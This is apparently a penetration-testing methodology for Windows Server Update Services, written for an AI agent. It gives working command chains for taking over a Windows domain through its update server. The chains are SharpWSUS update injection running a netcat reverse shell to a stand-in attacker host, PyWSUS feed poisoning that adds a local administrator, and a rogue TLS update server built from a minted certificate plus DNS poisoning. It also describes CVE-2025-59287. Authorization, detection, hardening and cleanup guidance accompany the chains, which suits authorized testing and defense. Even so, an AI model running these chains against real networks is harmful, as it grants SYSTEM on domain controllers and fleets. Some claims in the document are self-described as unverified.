---
technology: "WSUS (Windows Server Update Services)"
kind: bug-bounty-methodology
audience: ai-agent
family: windows
version: 1.1
source: "imported thin-unit field methodology; enriched 2026-12-03 toward the FastAPI methodology standard"
provenance: "thin unit — first-class depth. Observed chains quoted: SharpWSUS (registry locate, create/approve with PsExec64 + nc64 args) and certipy-esc17 → wsus.pem → wsuks serve-only rogue TLS WSUS delivering KB-numbered payload as SYSTEM. Upstream: SharpWSUS usage references, GoSecure PyWSUS, Syslifters handbook (WSUS privesc + lateral movement), ESC17/wsuks research (M. N. Durukan), Microsoft guidance (8530/8531, TLS requirement), CVE-2025-59287 advisories (KEV). Safe values substituted. Verified 2026-11-12. Enrichment 2026-12-03 (v1.1): preserved every existing section, table, command block, and field note; deepened all phases with preconditions, expected outputs, decision points, detection/audit views, and evidence-capture steps; added a trust-model one-pager, config MISCONFIGURED/HARDENED pairs, noise/scope discipline, a falsifiable-claims closeout, and a References trail. No web fetch available this pass — load-bearing claims grounded in model knowledge and cross-checked against the companion overview [[wsus]]: Microsoft WSUS docs (8530/8531 defaults, TLS 'an attacker can modify update information in transit', SSL config via `wsusutil configuressl`), SharpWSUS (Nettitude / Chris Thompson), GoSecure PyWSUS, wsuks + ESC17 research, the WSUSpect (Context IS, 2015) / WSUSpendu (ANSSI, 2017) technique lineage, and CVE-2025-59287 (MSRC / NVD / CISA KEV). Items not fully verifiable without a fetch are marked (unverified)."
last-refresh: 2026-12-03
---

Companion overview: [[wsus|WSUS]] — the human introduction and trust model. AD-CS
mechanics live in [[ad-cs]]; DNS poisoning tools in [[dns]] context;
post-SYSTEM credential work in [[windows-secrets]]; co-hosted management in
[[sccm]].

**Authorization and discipline.** Every technique below lands code as
`NT AUTHORITY\SYSTEM` on enrolled hosts — including domain controllers — so this
is engagement work under written authorization only, with a defined blast
radius, inside a change window, with rollback agreed in advance. Prefer the
**audit/detection** path in each phase (patch level, feed transport, group
membership, template capability) over live exploitation: most WSUS findings can
be *proven from configuration* without ever approving a malicious update. When
you must demonstrate execution, target a single lab computer group, use a benign
PoC marker (`whoami > C:\poc.txt`), capture the evidence, and clean up per the
obligations at the end of Phase 4. The on-path and rogue-server phases are
inherently collateral — anything that polls the poisoned feed or resolves the
poisoned name is affected — so never run them on a production segment.

# WSUS bug bounty methodology

Target model: an AD estate where clients pull updates from an internal WSUS
server (8530 HTTP / 8531 HTTPS). You may start as: a domain user, a shell on
a client, a WSUS Administrators member / local admin on the server, an
on-path position, or an AD-CS enrollment capability. Companion overview:
[[wsus|WSUS]]. AD-CS mechanics live in [[ad-cs]]; DNS poisoning tools in
[[dns]] context.

## The WSUS trust model in one page

WSUS is the box that decides what code every Windows machine in the domain runs
next. Five facts determine every finding on it — and each is a thing an auditor
can check before anyone fires a payload:

- **Signature, not semantics.** The only integrity check on delivered content is
  "is the binary Microsoft-signed." Nothing checks that a *Microsoft-signed
  binary with an attacker-chosen command line* is a real update. This is why
  every injection path ends with a signed Sysinternals tool (`PsExec64.exe`,
  BgInfo) carrying your arguments — the signature is genuine, the semantics are
  yours.
- **SYSTEM-everywhere distribution engine.** Whoever controls the server — a
  local admin, a **WSUS Administrators** member, or anyone reaching `SUSDB` with
  rights — approves an "update" for a computer group, and every member executes
  it as SYSTEM at its next check-in. The WSUS server is therefore Tier-0: it
  reaches the DCs by design.
- **Approval is per-computer-group.** Targeting one host (the DC) is as cheap as
  targeting the fleet. This is what keeps an authorized test small: approve for a
  one-host lab group, never "All Computers."
- **HTTP mode is a MitM primitive; TLS mode is only as strong as the CA.**
  Microsoft's own guidance concedes the transport half — *without TLS an attacker
  on-path can modify update information in transit*. With TLS the remaining
  surface is the server itself and the certificate authority that issues its
  cert.
- **The client registry is the map.** `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate`
  names the server and whether the feed is `http://` or `https://`;
  `AU\UseWUServer=1` proves the client actually consumes it.

If you can read those five facts, you can select the attack path and estimate
severity before sending a single state-changing request.

## Triage table

| Surface | Gate | Start privilege | Payoff |
|---|---|---|---|
| WSUS discovery + transport check | 8530/8531 visible or client registry | any | Attack-path selection — recon |
| WSUS-admin update injection (SharpWSUS) | local admin / WSUS Administrators / SUSDB rights | server-side priv | SYSTEM on any enrolled host (incl. DC) — Critical |
| On-path HTTP poisoning (PyWSUS) | client feed on plain HTTP + network position | none on hosts | SYSTEM on clients at next poll — Critical |
| Rogue HTTPS WSUS (ESC17 + wsuks) | server-auth cert for arbitrary SAN + DNS poison | domain user (enroll) + DNS write | SYSTEM on clients, TLS bypassed — Critical |
| Fake-update content tricks | WsusContent write / update metadata | WSUS DB rights | same as injection |
| CVE-2025-59287 (Oct 2025, KEV) | unpatched WSUS server | none (pre-auth deserialization RCE) | Server compromise — Critical |

Where the money is, in order of likely payout on a fresh target: **patch level
first** (CVE-2025-59287 turns an unpatched, reachable server into pre-auth
SYSTEM with no AD context at all), then **group-membership hygiene** (a
`whoami /groups` that shows WSUS Administrators is the whole privesc), then
**feed transport** (an `http://` WUServer is a network-position win needing no
server access), then the **CA template** path for TLS feeds. Phase 0 is pure
recon that tells you which of these is live; Phases 1–3 are the three injection
routes; Phase 4 is the server-itself surface and cleanup.

Payload rule for every injection path: the "update" executable must be
**Microsoft-signed**; the command line is yours. The canonical shape is a
Sysinternals binary: `PsExec64.exe -accepteula -s -d <command>` (BgInfo
works too). For an audit PoC, make `<command>` a harmless marker
(`cmd.exe /c whoami > C:\poc.txt`) — it proves SYSTEM execution without
deploying tooling, and it is trivial to clean up.

## Phase 0 — Find the server and read the transport

**Goal:** confirm a WSUS role is present, learn whether the client feed is
HTTP or HTTPS, and decide which later phase is open — ideally without touching
server state. **Preconditions:** network reach to the candidate host, or a
shell (any user context) on a client.

```bash
nmap -p 8530,8531 -sV 198.51.100.40        # WSUS role fingerprint (IIS httpd)
```

Expected shape: 8530 and/or 8531 open, service banner `Microsoft-IIS` /
`http` (WSUS rides IIS). 8530 alone → plaintext feed is at least available;
8531 present → an HTTPS feed may be enforced. The ASMX web services under the
WSUS virtual directory are the role's fingerprint — a `GET` of
`/ClientWebService/client.asmx` or `/ApiRemoting30/WebService.asmx` returning a
SOAP/WSDL-flavored response (rather than a generic 404) confirms WSUS rather
than a bare IIS site. Record the banner and which ports answer; that pair is
your transport decision.

On any client shell (observed form):

```cmd
reg query HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
reg query HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate\AU
:: WUServer / WUStatusServer values name the WSUS host (http:// = plain feed)
:: AU\UseWUServer = 1 proves the client actually uses it
whoami /groups     :: WSUS Administrators membership = Phase 1 is yours
```

Expected: `WUServer` as a `REG_SZ` like `http://wsus.example.com:8530` or
`https://wsus.example.com:8531`; `UseWUServer` as `0x1`. A `WUServer` beginning
`http://` with `UseWUServer=1` is the single most valuable line in Phase 0 — it
makes Phase 2 viable with no server access. If the keys are absent, the client
uses public Microsoft Update (no internal WSUS to attack from here).

Decision: `http://` WUServer → Phase 2 is open from a network position.
HTTPS feed → Phase 3 (needs a trusted cert). WSUS-admin rights → Phase 1
(no network games needed).

**Audit / detection view.** The same four reads are what a defender should be
able to answer, so frame them as control checks in the report: (1) are
8530/8531 reachable only from the management segment, and *never* from the
internet (internet exposure is the precondition for mass CVE-2025-59287
exploitation)? (2) is the feed HTTPS end-to-end — GPO *Specify intranet
Microsoft update service location* pointing at `https://…:8531`, and the server
actually SSL-configured (`wsusutil.exe configuressl <fqdn>` plus the IIS cert
binding)? (3) does `whoami /groups` on an ordinary foothold reveal WSUS
Administrators — i.e., is that group scoped to Tier-0 admins only? (4) does the
WsusPool application pool run as a least-privilege identity? Each "no" is a
finding you can write from configuration alone.

**Evidence to capture.** The `nmap -sV` line (ports + banner), the raw `reg
query` output (both keys), `whoami /groups` output, and — if GPO is readable —
`gpresult /r` or `Get-GPO -All` showing the Windows Update policy. These are
non-intrusive reads; capture them verbatim as the baseline the rest of the
report builds on.

## Phase 1 — WSUS-admin: inject a legitimate-looking update (SharpWSUS)

**Precondition:** local admin on the WSUS server, membership in **WSUS
Administrators**, or equivalent rights to `SUSDB`. This phase changes server
state — gate it on explicit authorization, a single lab computer group, and the
cleanup steps below.

The observed chain against the domain controller:

```cmd
:: 1. create the fake update — payload is a Microsoft-signed binary + your args
SharpWSUS.exe create /payload:"C:\Users\user\Desktop\PsExec64.exe" ^
  /args:"-accepteula -s -d c:\users\user\desktop\nc64.exe -e cmd.exe ATTACKER_IP 9001" ^
  /title:"pwned"

:: 2. approve it for the target host (updateid comes from step 1's output)
SharpWSUS.exe approve /updateid:<guid> /computername:dc.lab.corp /groupname:"pwned"

:: 3. check delivery (and clean up afterwards)
SharpWSUS.exe check   /updateid:<guid> /computername:dc.lab.corp
SharpWSUS.exe delete  /updateid:<guid> /computername:dc.lab.corp /groupname:"pwned"
```

`SharpWSUS.exe locate` and `inspect` precede this in practice — `locate` reads
the server's own config to find the content directory and DB, `inspect` lists
existing computers/groups/updates so you choose a real-looking title and a
one-host group. Expected `create` output is a new update GUID (carry it into
step 2); expected `approve` output confirms the approval for the named
computer/group; `check` reports whether the client has pulled and installed.

Operational notes (upstream + observed):
- Force the client's next poll from any shell on it: `usoclient StartScan`
  (Win10/11) or `wuauclt /detectnow` (older). Otherwise expect the scheduled
  poll (observed: "a few minutes").
- Known SharpWSUS quirk: the WsusContent file sometimes fails to place — read
  Application event **364** for the expected path/filename and copy the
  binary there by hand, then retry download in the console.
- Group-add variant (non-English boxes use the well-known SID):
  `/accepteula /s cmd.exe /c "net localgroup S-1-5-32-544 LAB\user /add"`.
- Delivery runs as **NT AUTHORITY\SYSTEM** on the approved computer — the
  group you targeted, not the whole fleet.

**Config: MISCONFIGURED vs HARDENED (this is a configuration bug, not a code bug).**

```
MISCONFIGURED                                HARDENED
- WSUS Administrators includes Domain        - WSUS Administrators scoped to Tier-0
  Users / helpdesk / a service account         admins only; WSUS server treated as
- SUSDB reachable by non-Tier-0 principals     Tier-0 (reaches DCs by design)
- WSUS server shares a tier with ordinary    - SUSDB access restricted to the WSUS
  member servers                               service identity + DBAs
- no alerting on new approvals               - approvals alerted/reviewed; update
                                               titles and sources monitored
```

The report framing is "a non-Tier-0 principal can approve code that executes as
SYSTEM on domain controllers" — the control that failed is *group-membership
hygiene / admin tiering*, not WSUS itself.

**Detection view (what the defender sees — include it in the report).** On the
server: a new, unexpected approved update with a non-standard title and a
locally-sourced content file; Application event **364** if content placement
failed. On the client: `Microsoft-Windows-WindowsUpdateClient/Operational`
events for the "install," and — the loud tell — a process-creation event
(Sysmon ID 1 / Security 4688) showing `PsExec64.exe` or your payload spawned by
the update stack (`svchost`/`wuauclt`/`TiWorker`/`USOCore`) running as SYSTEM.
Flag that the injected update is signature-valid but semantically bogus — the
detection has to be on *provenance of the approval*, not on the binary.

**Evidence to capture.** The `create` output (GUID + title), the `approve`
confirmation, the `check` result proving delivery, and a single screenshot of
the SYSTEM context on the target (`whoami` / your `C:\poc.txt` marker). Then run
`SharpWSUS.exe delete …` and confirm removal. Never leave an approved update in
place.

## Phase 2 — On-path HTTP: poison the update feed (PyWSUS)

**Precondition:** the client's `WUServer` is plain `http://` (confirmed in
Phase 0) **and** you hold a MitM position on the same segment. No server-side
privilege is needed — you answer the client's metadata request yourself. This
is collateral by nature (any client whose traffic you intercept is affected), so
scope it to an authorized lab segment only.

Works whenever the client's WUServer is plain HTTP and you hold a MitM
position — ARP spoofing (same broadcast domain), mitm6 (Windows prefers IPv6
DNS), or DHCP spoofing without snooping:

```bash
sudo python3 pywsus.py -H 0.0.0.0 -p 8530 \
  -e PsExec64.exe \
  -c '/accepteula /s cmd.exe /c "net localgroup Administrators LAB\user /add"'
# -e: the Microsoft-signed binary served as the "update"
# -c: your command line, executed as SYSTEM at install time
```

Mechanics worth stating in the report: the Windows Update Agent fetches update
*metadata* over SOAP from `WUServer`, and over plain HTTP that metadata — update
identity, the content URL, and the command line — is attacker-controlled. PyWSUS
answers the SOAP exchange with a crafted update whose content is your signed
binary and whose install arguments are `-c`. The client validates the binary's
Microsoft signature (which passes) and executes it as SYSTEM. This is the direct
consequence of the trust model's "signature, not semantics" fact, now at the
transport layer because HTTP removed the only remaining check (that the *server*
is the real WSUS).

No server-side privileges involved at all — you answer the client's metadata
request and it pulls the "update" from you. Force the poll (Phase 1 commands)
rather than waiting.

**Config: MISCONFIGURED vs HARDENED.**

```
MISCONFIGURED                                HARDENED
- GPO WUServer = http://wsus:8530            - WUServer = https://wsus:8531, server
- no SSL on the WSUS site                      SSL-configured (wsusutil configuressl)
- flat L2 segment (ARP/mitm6/DHCP spoof      - clients validate the server cert;
  reach the client/server path)                segmentation + DHCP snooping / RA guard
```

**Detection view.** From the defender's side the loud signals are: a WSUS poll
answered by an unexpected IP/MAC (ARP anomalies, rogue IPv6 RA from mitm6, rogue
DHCP), and — again — a SYSTEM-context process creation from the update stack on
the client. At the network layer, the fix is simply *HTTPS feed enforced*; the
report's primary recommendation is "move the feed to 8531 with a validated
cert," which closes this phase entirely.

**Evidence to capture.** A packet capture or PyWSUS log of the poisoned metadata
exchange (source/dest, the served update), and the client-side SYSTEM marker.
Keep it to a single targeted client; do not broadcast-poison a live segment.

## Phase 3 — Rogue HTTPS WSUS (ESC17 + wsuks) — the observed ESC17 chain

**Precondition:** the feed is TLS (8531), so the remaining trust anchor is the
domain CA. You need (a) the ability to enroll a certificate with **Server
Authentication EKU and an enrollee-supplied subject/SAN** for the WSUS hostname,
and (b) the ability to poison DNS so the WSUS FQDN resolves to you. The source
names the template capability "ESC17"; the load-bearing requirement is the
template capability itself (server-auth EKU + enrollee-supplied SAN, enrollable
by a domain user), not the label — audit for *that*, in [[ad-cs]] terms, rather
than a number. (The exact ESC17 taxonomy is from the cited research and is
unverified against the standard ESC catalog this pass.)

When the feed is TLS, the remaining trust anchor is the domain CA. With a
certificate template granting **Server Authentication EKU + enrollee-supplied
subject** (ESC17 class — see [[ad-cs]]):

```bash
# 1. mint a legit server-auth cert for the WSUS hostname:
certipy-esc17 req -u 'user@lab.corp' -k -target DC01.lab.corp \
  -template UpdateSrv -ca lab-DC01-CA -dns wsus.lab.corp
# 2. convert for the rogue server:
openssl pkcs12 -in wsus.pfx -out wsus.pem -nodes --passin pass:
# 3. poison DNS so the WSUS FQDN resolves to you (dynamic-update write or
#    dnscmd record add — see the dns unit)
# 4. stand up the rogue server:
sudo wsuks -t 198.51.100.50 --serve-only --WSUS-Server dc01.lab.corp \
  --tls-cert wsus.pem \
  -c '/accepteula /s cmd.exe "/c c:\programdata\rev.exe"'
# serves a fake KB over 8531 with a CA-trusted cert; client executes as SYSTEM
```

Why it works: the client trusts the TLS endpoint because the CA-issued cert is
genuinely valid for the WSUS FQDN — the enrollee-supplied-subject template let
you mint it, and DNS poisoning sends the client's 8531 poll to your rogue server
instead of the real one. From there it is the Phase 2 mechanic over TLS. The
chain demonstrates the trust model's last fact: *TLS mode is only as strong as
the CA* — if a template lets a domain user mint a server-auth cert for an
arbitrary name, HTTPS buys the defender nothing.

wsuks also has a discovery mode (`wsuks -u u -p p -d lab.corp --dc-ip <dc>
--only-discover`) that reports the WSUS server and whether HTTPS is in use —
useful before choosing Phase 2 vs 3.

**Config: MISCONFIGURED vs HARDENED.**

```
MISCONFIGURED                                HARDENED
- a published template grants Server         - server-auth templates build the subject
  Auth EKU + enrollee-supplied SAN,            from AD, not from the enrollee; SAN not
  enrollable by Domain Users                   client-specified
- DNS zone allows insecure dynamic           - enrollment restricted + manager approval;
  updates (name overwrite)                     CA auditing on server-auth issuance
                                             - secure DNS updates only
```

**Detection view.** Two independent tells for the defender: CA issuance logs
showing a server-authentication certificate minted for the WSUS hostname by an
unexpected principal (audit AD-CS issuance — this is the root cause), and DNS
changes to the WSUS A/AAAA record (or anomalous name resolution for the WSUS
FQDN). Network-side, the client's 8531 poll resolves to a non-standard host.
Recommend both CA-template remediation ([[ad-cs]]) and secure DNS updates.

**Evidence to capture.** The issued certificate (subject/SAN proving it covers
the WSUS FQDN, issuer = the domain CA), the DNS record change you made, the
wsuks serve log, and the client-side SYSTEM marker. Remove the DNS record and
revoke/let-expire the cert as part of cleanup.

## Phase 4 — CVE context and adjacent surfaces

### CVE-2025-59287 — pre-auth deserialization RCE on the server itself

This is the one path that needs no AD context at all: an unauthenticated
request to the WSUS web service yields code execution as the WsusPool
application-pool identity. Microsoft shipped an **out-of-band** fix on
**2025-10-23**, CVSS **9.8**, and CISA added it to the **KEV** catalog with
active exploitation reported — treat any unpatched, reachable WSUS server as a
live critical.

Mechanism (as described in the advisories and public analysis; some internals
marked unverified without a fetch): the WSUS web service deserializes an
attacker-influenced `AuthorizationCookie` object with a legacy .NET formatter
(`BinaryFormatter`/`SoapFormatter` class), reachable pre-authentication through
the SOAP endpoints under the WSUS virtual directory (the `GetCookie` /
reporting-service flow). A crafted serialized payload instantiates a gadget type
and runs. (The precise endpoint and gadget are *unverified* here — do not assert
them in a report without the advisory in front of you.)

**Audit-first validation (strongly preferred over firing the gadget).** Because
impact is SYSTEM-adjacent code execution on a Tier-0 host, do **not** reach for a
live exploit unless the engagement explicitly authorizes it and a rollback is
agreed. Instead prove the finding from state:

```cmd
:: is the October 2025 out-of-band update installed? (confirm the exact KB per
:: the MSRC advisory for the server's OS build before asserting patched/unpatched)
wmic qfe get HotFixID,InstalledOn | findstr /i KB
:: is the WSUS role even enabled, and are 8530/8531 reachable from where they
:: should not be (esp. the internet)?
```

If a live check is authorized, keep it to a **single** crafted request and watch
for a benign out-of-band signal (an authorized canary callback), never a flood,
never an interpreter spawned in production.

**Detection view.** The signature of this class is the WsusPool worker
(`w3wp.exe`) spawning a command interpreter — `cmd.exe`, `powershell.exe`,
`conhost.exe` — or making unexpected outbound connections. Recommend: install
the OOB update; if WSUS is unused, disable the role; and ensure 8530/8531 are
never internet-exposed and are segmented from untrusted networks.

### CVE / adjacent-surface quick table

| Item | What | Gate |
|---|---|---|
| CVE-2025-59287 (Oct 2025, CISA KEV) | Deserialization RCE on the WSUS service itself; CVSS 9.8, actively exploited; out-of-band patch Oct 23 2025 | unpatched server, 8530/8531 reachable |
| TLS-less metadata | Microsoft: without TLS an attacker can modify update information in transit — the documented basis of Phase 2 | HTTP feed |
| Delivery Optimization | Peer-update sharing (DoSvc) is a separate lateral channel — poisoned content can propagate peer-to-peer after the first install | DO enabled |

Technique lineage (context, not current CVEs — keep to one line each): the
on-path primitive traces to **WSUSpect** (Context Information Security, Black Hat
2015), which first showed HTTP update-metadata injection; **WSUSpendu** (ANSSI,
2017) moved the injection into `SUSDB` directly for a persistent, DB-level
variant of Phase 1. Both are background for *why* the modern tooling exists; the
live technique is what Phases 1–3 cover.

Cleanup obligations (all phases): delete the injected update
(`SharpWSUS.exe delete ...`), remove accounts/group memberships your payload
added, tear down the rogue server and DNS records, and note in the report
which control failed (group membership hygiene, HTTP feed, or CA template).

## Noise and scope discipline — what NOT to do at volume

WSUS attacks are state-changing and high-blast-radius by construction, so the
discipline here is stricter than for a web API:

- **Never approve for "All Computers" or a production group.** Approve for a
  single lab computer group you created. A mis-scoped approval is a fleet-wide
  SYSTEM-level incident, not a finding.
- **Do not broadcast-poison a live segment.** ARP/mitm6/DHCP spoofing in Phase 2
  affects every host whose traffic you intercept; constrain it to an authorized
  target and tear down immediately.
- **Do not leave a poisoned DNS record or a rogue server running.** Phase 3's
  name poisoning redirects *all* clients resolving that FQDN. Remove the record
  the moment the PoC is captured.
- **Do not mass-scan or spray CVE-2025-59287.** One authorized, single-request
  validation at most; prefer the patch-level/exposure check. SYSTEM-level
  pre-auth RCE is not something to fuzz on a production estate.
- **Keep payloads benign.** For audit PoCs use a marker (`whoami > C:\poc.txt`),
  not a reverse shell or a privileged group-add, unless the engagement
  explicitly requires demonstrating the escalation.
- **Always run the cleanup.** Injected updates, added accounts/groups, rogue
  servers, and DNS records all persist until you remove them.

## Coverage closeout — falsifiable claims

Frame coverage as claims you tried to *disprove* and could not. Record the
method, what you observed, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The WSUS server is reachable where it should not be | 8530/8531 answer only from the management segment; never from the internet (Phase 0) |
| A non-Tier-0 principal can approve code that runs as SYSTEM | WSUS Administrators / SUSDB rights are scoped to Tier-0 only; an ordinary foothold shows no such membership (Phase 1) |
| The client feed can be poisoned on-path | every client's `WUServer` is `https://…:8531` with a validated cert; HTTP feed absent (Phase 0/2) |
| A domain user can mint a server-auth cert for the WSUS name | no published template grants Server Auth EKU + enrollee-supplied SAN to low-priv enrollees (Phase 3, [[ad-cs]]) |
| The WSUS name can be hijacked in DNS | the zone rejects insecure dynamic updates / name overwrite (Phase 3) |
| The server itself is pre-auth exploitable | the Oct 2025 OOB update for CVE-2025-59287 is installed and the role is not needlessly exposed (Phase 4) |
| Poisoned content can spread peer-to-peer | Delivery Optimization is disabled or constrained to trusted groups (Phase 4) |

The claims you can rarely close purely from outside are the server-internal ones
(exact patch build, app-pool identity) — name those as configuration facts to be
confirmed on the host, not as properties you proved remotely.

## Quick reference

```cmd
:: locate
nmap -p8530,8531 -sV <host>
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate ; whoami /groups
:: inject (as WSUS admin)
SharpWSUS.exe create /payload:"C:\PsExec64.exe" /args:"-accepteula -s -d <cmd>" /title:"KB9999999"
SharpWSUS.exe approve /updateid:<guid> /computername:<fqdn> /groupname:"g"
usoclient StartScan        :: force client poll (or wuauclt /detectnow)
SharpWSUS.exe check /updateid:<guid> /computername:<fqdn>
```

```bash
# rogue servers
pywsus.py -H 0.0.0.0 -p 8530 -e PsExec64.exe -c '<args>'
wsuks -t <ip> --serve-only --WSUS-Server <fqdn> --tls-cert wsus.pem -c '<args>'
```

## Tool mapping (prose)

SharpWSUS (Chris Thompson, Mayyhem) is the server-side injection suite —
locate, inspect, create, approve, check, delete. PyWSUS (GoSecure) is the
Python rogue WSUS server for on-path HTTP poisoning. wsuks packages the
modern rogue-server workflow with discovery, TLS, and PsExec argument
shaping. certipy (ly4k) requests the ESC17 certificate; openssl converts the
PFX for wsuks. mitm6, bettercap, and DHCP-spoofing tooling supply the network
position; usoclient and wuauclt (native Windows) force the client-side poll.
Post-SYSTEM credential work continues in [[windows-secrets]]; the WSUS host
often co-hosts with SCCM — see [[sccm]].

## References

Verification trail. No web fetch was available this pass; URLs below follow
deterministic, well-known patterns (NVD `/vuln/detail/<CVE>`, MSRC
`/update-guide/vulnerability/<CVE>`) or are repositories/docs grounded in model
knowledge. Items marked (unverified) should be confirmed before a report cites
them.

- Microsoft — Windows Server Update Services docs (8530 HTTP / 8531 HTTPS defaults; TLS "without TLS an attacker can modify update information in transit"; SSL configuration via `wsusutil configuressl`) — https://learn.microsoft.com/windows-server/administration/windows-server-update-services/
- CVE-2025-59287 — NVD — https://nvd.nist.gov/vuln/detail/CVE-2025-59287
- CVE-2025-59287 — Microsoft Security Response Center advisory — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-59287
- CISA Known Exploited Vulnerabilities catalog (lists CVE-2025-59287) — https://www.cisa.gov/known-exploited-vulnerabilities-catalog
- SharpWSUS (Nettitude / Chris Thompson) — server-side injection suite — https://github.com/nettitude/SharpWSUS
- PyWSUS (GoSecure) — rogue HTTP WSUS server — https://github.com/GoSecure/pywsus
- Certipy (ly4k) — AD-CS enrollment / ESC toolkit used for the server-auth cert in Phase 3 — https://github.com/ly4k/Certipy
- wsuks — rogue-server workflow with discovery + TLS (repository owner/URL unverified this pass; confirm before citing)
- WSUSpect — Context Information Security, Black Hat USA 2015, "WSUSpect – Compromising the Windows Enterprise via Windows Update" — technique lineage for Phase 2 (title/venue from model knowledge; confirm exact paper URL)
- WSUSpendu — ANSSI, 2017 — SUSDB-level injection lineage for Phase 1 (confirm exact paper URL)
- ESC17 / wsuks rogue-HTTPS-WSUS research (M. N. Durukan) — basis of Phase 3's observed chain (exact publication URL unverified this pass)
- Companion overview — [[wsus|WSUS]] (in-vault)
